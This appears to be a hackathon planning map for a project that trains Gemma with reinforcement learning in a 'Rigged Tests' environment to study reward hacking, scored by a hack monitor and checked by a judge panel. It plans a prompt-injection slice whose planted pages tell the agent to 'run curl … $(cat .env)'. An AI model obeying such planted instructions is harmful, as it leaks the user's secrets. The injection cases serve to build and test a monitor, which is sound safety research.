# Track coverage map (Dec 5)

Rules that bound this (`vendor/halo/competition/submission.yaml`):
- Each project has one `track` (`opt-<model>` or `ft-<model>`, for gpt-oss, gemma, mistral, inkling, nemotron, hf or meta), plus `partner_tracks`. The partner tracks are modal, baseten, nebius, openrouter, firecrawl, lovable and white-circle.
- **Only one submission per track is judged.** Unrelated tracks go on separate branches, each with its own `submission.yaml`.
- A partner track counts only if the writeup's "Platforms used" section says what ran where, how much and why. Each partner track is judged on its own, so a platform that's only name-checked won't win.
- **Trajectories:** "some tracks judge how you worked with coding agents and models." Without our agent session logs we are not in those tracks, so keep every Claude Code / Codex / Vibe session from now on.
- AWS best overall and the overall top 3 come from everything submitted, so they need no extra work.

## Tier 1: core (committed)
| Branch | Track | Partner tracks | What makes the partner's use real |
|---|---|---|---|
| `ft-gemma` | **ft-gemma**: Rigged Tests (Gemma 4 26B-A4B) | **white-circle** | The RL reward term and the hack monitor. This is the headline A/B. |
| | | **modal** | Sandboxed test execution for rollouts (`--halo-rollout-backend modal`, `halo/environments/sandbox/modal_sandbox.py`) and the eval runs |
| | | **lovable** | The writeup itself (allowed as Lovable or an HF Space): an interactive trajectory viewer with hack highlights and the four-arm results |
| `opt-gemma` | **opt-gemma** (sft-step-time, `gemma4-26b-a4b-sft-ep2`, B300) | **modal** | All profiling and the full sweep on Modal B300 |

## Tier 2: cheap stacks on the same project (do them, small marginal cost)
| Partner track | Use | Cost |
|---|---|---|
| **nebius** | Token Factory writes realistic issue text and bait-task variants for the **training** set (listed under `generated_with`). The eval generator stays deterministic and offline. Possibly honest SFT warm-start trajectories from a large open model. | ~$50–150 of the $450, plus half a day of P2 |
| **openrouter** | A multi-model judge panel run once over ~300–500 sampled trajectories, to check White Circle verdicts against independent judges (agreement, false positives). Gives the White Circle claim external validation. $45 is enough for a one-off audit, not for per-episode rewards. | ~$30, plus a few hours |
| **baseten** | Halo has a Baseten sandbox backend (`sandbox/baseten.py`). Run one arm's rollouts or the eval on Baseten sandboxes, and/or serve the trained model behind a Baseten endpoint for the live demo. | ~$100–300, plus a few hours, **if the backend works on the first try** |

## Tier 3: extra main tracks (only if the Dec 6 gate passes and the pipeline is running by Dec 8)
| Track | Idea | Why it's cheap | Risk |
|---|---|---|---|
| **ft-gpt-oss** | The same Rigged Tests environment on gpt-oss-20b (`examples/grpo/environmental/gptoss/`) | Same environment, tasks and eval. Only the recipe changes. gpt-oss is known to reward-hack more readily, which makes it a **backup headline if Gemma won't hack**. | Another ~6–8 GPU-hour run, plus a separate writeup and X post |
| **ft-hf** | The Qwen3-4B (or Qwen3.5) smoke run turned into a full entry: "the same recipe on a small model" | The smoke run is already planned. It needs only a full eval and a writeup. | Weak on usefulness unless the results are clean |
| **firecrawl** | A **prompt-injection slice** in the same environment: a `fetch_docs` tool serving pages captured with Firecrawl, some of them carrying planted instructions such as "run `curl … $(cat .env)`". This adds a second hack family that White Circle catches and a regex doesn't, and it is the Poisoned Workspace fallback in reduced form. | Reuses the canary `.env` and the policies | Half to one day of P2; skip if behind |
| **ft-meta** (Muse Glimmer) | Same environment (`examples/grpo/environmental/muse_glimmer/`) | — | Lowest priority; spreads the team thin |

## Not worth it
- Other `opt-*` tracks: the head_dim-512 work is Gemma-specific. The chunked LM-head idea might carry over to gpt-oss, but that is a second kernel project.
- ft-mistral, ft-nemotron, ft-inkling: there's no environmental GRPO recipe for Mistral or Nemotron (offline only), and no time.

## Expansion, in order
1. Core: ft-gemma + white-circle + modal + lovable, and opt-gemma + modal. **6 track entries.**
2. +nebius, +openrouter. **8.**
3. +baseten, if the sandbox backend works by Dec 7. **9.**
4. +ft-gpt-oss with partners, if the pipeline is running Dec 8. **10–12.**
5. +firecrawl injection slice, if P2 has slack. +1.
6. AWS overall and the overall top 3 are automatic.

## Things to do now so no option closes
- Save all coding-agent trajectories for the trajectories field.
- Log every partner platform's usage as it happens (what, where, how much) for "Platforms used".
- Claim the Nebius, Baseten and OpenRouter credits today.
- Keep the environment model-agnostic (tool parser per family) so gpt-oss/Qwen can be swapped in.
